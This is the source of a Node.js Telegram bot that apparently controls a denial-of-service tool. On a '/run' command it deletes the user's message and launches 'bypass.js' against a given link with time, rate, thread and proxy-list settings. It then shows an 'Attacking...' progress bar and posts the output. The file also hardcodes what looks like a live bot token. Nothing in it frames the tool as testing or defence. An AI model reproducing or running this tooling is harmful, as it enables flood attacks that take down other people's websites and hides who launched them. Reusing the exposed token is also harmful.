const { spawn } = require("child_process");
const TelegramBot = require("node-telegram-bot-api");

const token = process.env.BOT_TOKEN || "8496777105:AAH81zzsWO9H69aKzgSivXY25BlWD_y5kFE";
const bot = new TelegramBot(token, { polling: true });

// Command format: /run <link> <time> <rate> <threads>
bot.onText(/\/run (.+) (.+) (.+) (.+)/, (msg, match) => {
  const chatId = msg.chat.id;

  // 🔥 Delete the user's command immediately
  bot.deleteMessage(chatId, msg.message_id).catch(() => {});

  const link = match[1];
  const time = parseInt(match[2]); // total duration
  const rate = match[3];
  const threads = match[4];
  const proxyFile = "proxy.txt"; // auto

  // Step 1: Initial bot message
  bot.sendMessage(
    chatId,
    `🚀 SIGMA RUNNING...\n\n🔗 ${link}\n⏱️ Time: ${time}\n📡 Rate: ${rate}\n🧵 Threads: ${threads}\n📂 Proxy: ${proxyFile}`
  ).then(sentMessage => {
    const startTime = Date.now();
    let outputBuffer = "";
    let lineCount = 0;

    // Step 2: Run bypass.js with arguments
    const child = spawn("node", ["bypass.js", link, time, rate, threads, proxyFile]);

    // Collect stdout
    child.stdout.on("data", (data) => {
      const lines = data.toString().split("\n");
      lineCount += lines.length;
      outputBuffer += data.toString();
    });

    // Collect stderr
    child.stderr.on("data", (data) => {
      outputBuffer += `\n[stderr] ${data.toString()}`;
    });

    // Step 3: Animated progress every 2s
    const icons = ["⏳", "🔥", "🚀", "⚡", "💣"];
    let iconIndex = 0;

    const progressInterval = setInterval(() => {
      const elapsed = Math.floor((Date.now() - startTime) / 1000);
      const currentIcon = icons[iconIndex % icons.length];
      iconIndex++;

      // Progress bar calculation (20 blocks)
      const percent = Math.min((elapsed / time) * 100, 100);
      const totalBars = 20;
      const filledBars = Math.round((percent / 100) * totalBars);
      const bar = "█".repeat(filledBars) + "░".repeat(totalBars - filledBars);

      bot.editMessageText(
        `${currentIcon} Attacking...\n\n🔗 ${link}\n⏱️ Time: ${time}\n📡 Rate: ${rate}\n🧵 Threads: ${threads}\n📂 Proxy: ${proxyFile}\n📊 Lines processed: ${lineCount}\n⏱️ Elapsed: ${elapsed}s / ${time}s\n📈 Progress: [${bar}] ${percent.toFixed(0)}%`,
        {
          chat_id: chatId,
          message_id: sentMessage.message_id
        }
      ).catch(() => {});
    }, 2000);

    // Step 4: When script finishes
    child.on("close", (code) => {
      clearInterval(progressInterval);
      const elapsed = ((Date.now() - startTime) / 1000).toFixed(1);

      // Delete the progress message
      bot.deleteMessage(chatId, sentMessage.message_id).catch(() => {});

      // Final full bar (always 100%)
      const finalBar = "█".repeat(20);

      // Send clean final summary
      let summary = `✅ Done in ${elapsed}s\n\n🔗 ${link}\n⏱️ Time: ${time}\n📡 Rate: ${rate}\n🧵 Threads: ${threads}\n📂 Proxy: ${proxyFile}\n📊 Total lines: ${lineCount}\n📈 Progress: [${finalBar}] 100%`;

      bot.sendMessage(
        chatId,
        summary + `\n\n\`\`\`\n${outputBuffer.slice(-500)}\n\`\`\``,
        { parse_mode: "Markdown" }
      );
    });
  });
});

